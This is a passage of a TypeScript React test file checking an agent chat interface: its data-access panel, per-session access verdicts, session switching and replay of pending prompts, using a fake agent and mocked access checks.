  expect(dataAccess).toHaveBeenCalledExactlyOnceWith({ sessionId, view: props.view });

  fireEvent.click(screen.getByRole("button", { name: "Data access" }));
  const panel = within(await screen.findByRole("dialog", { name: "Data access" }));
  expect(await panel.findByText("Only agent managers can view its grants.")).toBeTruthy();
  expect(panel.getByText("Access changes apply to Scout across all conversations.")).toBeTruthy();
  expect(dataAccess).toHaveBeenLastCalledWith({ sessionId, includeGrants: true, grantOffset: 0 });
});

test("a late current-view check cannot supply a verdict for a different selected session", async () => {
  const agent = new FakeAcpAgent(2);
  const firstId = await agent.history("First question", "First answer");
  const secondId = await agent.history("Second question", "Second answer");
  const subject = { subject: "auth/user:usr_scout", subject_type: "auth/user", subject_relation: "" };
  let resolveFirst!: (read: { current_view: "READABLE" } & typeof subject) => void;
  const late = new Promise<{ current_view: "READABLE" } & typeof subject>((resolve) => { resolveFirst = resolve; });
  const dataAccess = vi.fn<NonNullable<AcpProviderOptions["dataAccess"]>>(async ({ sessionId }) =>
    sessionId === firstId ? late : { ...subject, current_view: "DENIED" as const });
  const { Provider } = native(agent, { sessionBootstrap: { session_id: firstId }, dataAccess });
  render(<Provider><AgentChat draftSurface="dock" agentId="agt-1" view={props.view} renderSessionNavigation={(sessions) =>
    <button type="button" disabled={!sessions.ready} onClick={() => sessions.select(secondId)}>Open second conversation</button>
  } /></Provider>);
  await waitFor(() => expect(dataAccess).toHaveBeenCalledWith({ sessionId: firstId, view: props.view }));

  const selectSecond = screen.getByRole<HTMLButtonElement>("button", { name: "Open second conversation" });
  await waitFor(() => expect(selectSecond.disabled).toBe(false));
  fireEvent.click(selectSecond);
  await screen.findByText("Second answer");
  await screen.findByText("The agent cannot read this record.");
  expect(dataAccess).toHaveBeenCalledWith({ sessionId: secondId, view: props.view });
  await act(async () => { resolveFirst({ ...subject, current_view: "READABLE" }); await late; });
  expect(screen.queryByText("The agent can read this record.")).toBeNull();
  expect(screen.getByText("The agent cannot read this record.")).toBeTruthy();
});

test("the access panel starts a native conversation before the first prompt", async () => {
  const agent = new FakeAcpAgent(2);
  const dataAccess = vi.fn(({ includeGrants }: { includeGrants?: boolean }) => ({
    subject: "auth/user:usr_scout", subject_type: "auth/user", subject_relation: "",
    current_view: includeGrants ? null : "RESTRICTED" as const, grants: [], next_grant_offset: null,
  }));
  const { Provider } = native(agent, { sessionBootstrap: { session_id: null }, dataAccess });
  render(<Provider><AgentChat draftSurface="dock" agentName="Scout" agentId="agt-1" sessionId={undefined} view={props.view} /></Provider>);
  await screen.findByPlaceholderText("Message Scout…");
  const trigger = screen.getByRole("button", { name: "Data access" });
  fireEvent.click(trigger);
  const panel = within(await screen.findByRole("dialog", { name: "Data access" }));
  fireEvent.click(await panel.findByRole("button", { name: "New conversation" }));
  await panel.findByText("Deployment policy blocks this agent from using the current view.");
  expect(agent.prompts).toHaveLength(0);
  expect(dataAccess).toHaveBeenCalledWith({ sessionId: "s-1", view: props.view });

  fireEvent.keyDown(document.activeElement!, { key: "Escape" });
  await waitFor(() => expect(screen.queryByRole("dialog", { name: "Data access" })).toBeNull());
  await waitFor(() => expect(document.activeElement).toBe(trigger));
});

test("a reopened session replays its answered turns and shows a still-pending prompt as waiting", async () => {
  const agent = new FakeAcpAgent(2);
  const sessionId = await agent.history("Answered question", "Answered reply");
  await agent.update(sessionId, { sessionUpdate: "user_message", messageId: "pending-user", content: [{ type: "text", text: "Still waiting" }] });
  await agent.state(sessionId, "running");
  const { Provider } = native(agent, { sessionBootstrap: { session_id: sessionId } });
  render(<Provider><AgentChat draftSurface="dock" agentId="agt-1" /></Provider>);
  await screen.findByText("Answered reply");
  expect(screen.getByText("Answered question")).toBeTruthy();
  expect(await screen.findByText("Still waiting")).toBeTruthy();
  expect(await screen.findByText("Agent is thinking…")).toBeTruthy();
});

test("the agent's own record is not offered as a data-access warning", async () => {
  const agent = new FakeAcpAgent(2);
  const sessionId = await agent.history("A shared session", "An answer");
  const dataAccess = vi.fn(() => ({
    subject: "auth/user:usr_scout", subject_type: "auth/user", subject_relation: "",
    current_view: "DENIED" as const, grants: null, next_grant_offset: null,
  }));
  const { Provider } = native(agent, { sessionBootstrap: { session_id: sessionId }, dataAccess,
    sessionAccess: () => ({ status: "IDLE", permissions: [] }),
    resources: [testDataResource("agents.Agent", { modelName: "agent", resourceType: "agents/agent" })] });
  render(<Provider><AgentChat draftSurface="dock" agentId="agt-1" view={{ kind: "record", type: "agents/agent", sqid: "agt-1" }} /></Provider>);
  await screen.findByText("An answer");
  await waitFor(() => expect(dataAccess).toHaveBeenCalled());
  await act(async () => undefined);
  expect(screen.queryByText("The agent cannot read this record.")).toBeNull();
});

test("switching sessions keeps the session list available through the reconnect", async () => {
  const agent = new FakeAcpAgent(2);
  const firstId = await agent.history("First question", "First answer");
  const secondId = await agent.history("Second question", "Second answer");
  const { Provider } = native(agent, { sessionBootstrap: { session_id: firstId } });
  const seen: boolean[] = [];
  render(<Provider><AgentChat draftSurface="dock" agentId="agt-1" renderSessionNavigation={(sessions) => {
    seen.push(sessions.available);
    return <button type="button" disabled={!sessions.ready} onClick={() => sessions.select(secondId)}>Open second conversation</button>;
  }} /></Provider>);
  const selectSecond = screen.getByRole<HTMLButtonElement>("button", { name: "Open second conversation" });
  await waitFor(() => expect(selectSecond.disabled).toBe(false));
  const from = seen.length;
  fireEvent.click(selectSecond);
  await screen.findByText("Second answer");
  expect(seen.slice(from).every(Boolean)).toBe(true);
});

test("operator ACP keeps its current-view attachment without offering native data access", async () => {
  const renderPrompt = vi.fn(async () => "Operator view context");
  const { Provider, agent } = native(new FakeAcpAgent(1), { renderPrompt, sessionBootstrap: null });
  render(<Provider><AgentChat draftSurface="dock" agentId="agt-1" view={props.view} /></Provider>);
  const input = await screen.findByPlaceholderText("Message the agent…");
  expect(screen.getByText("Current view")).toBeTruthy();
  expect(screen.queryByRole("button", { name: "Data access" })).toBeNull();
  fireEvent.change(input, { target: { value: "Check my current view" } });
  fireEvent.click(screen.getByRole("button", { name: "Send" }));
  await waitFor(() => expect(agent.prompts).toHaveLength(1));
  expect(renderPrompt).toHaveBeenCalledOnce();

  expect(screen.queryByText("Start a conversation to check the agent’s access.")).toBeNull();
  fireEvent.click(screen.getByRole("button", { name: "Conversation options" }));
  await screen.findByRole("menuitem", { name: "Session settings" });
  expect(screen.queryByRole("menuitem", { name: "Data access" })).toBeNull();
});
